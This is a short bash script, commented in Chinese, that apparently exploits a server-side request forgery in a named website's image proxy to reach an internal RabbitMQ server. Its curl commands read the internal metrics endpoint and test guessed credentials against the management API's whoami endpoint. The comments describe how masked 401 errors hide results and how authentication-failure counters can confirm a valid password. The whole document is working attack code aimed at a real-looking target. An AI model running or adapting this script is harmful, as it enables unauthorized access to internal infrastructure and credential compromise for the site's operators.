#!/bin/bash
# 经 GET-only SSRF 检查 RabbitMQ 管理面口令（示意，全部请求走图片代理）
PROXY='https://tiltrips.com/cdn/images/i<RANDOM>/?url='
enc(){ python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$1"; }
# 1) 指标端点（真实可读即 200 大 body）
curl -sS --noproxy '*' "${PROXY}$(enc 'http://10.3.60.212:9419/metrics')" -o rmq_metrics.body -w '%{http_code} %{size_download}\n'
# 2) 口令判定（whoami 对任意已认证用户开放；上游 401 会被代理掩成 404 自身页）
curl -sS --noproxy '*' "${PROXY}$(enc 'http://USER:PASS@10.3.60.212:15672/api/whoami')" -o who.out -w '%{http_code} %{size_download}\n'
# 3) 交叉验证（推荐）：请求前后各读一次 9419 的
#    rabbitmq_auth_attempts_failed_total{protocol="http"} —— 无效口令 +1，有效口令 succeeded +1
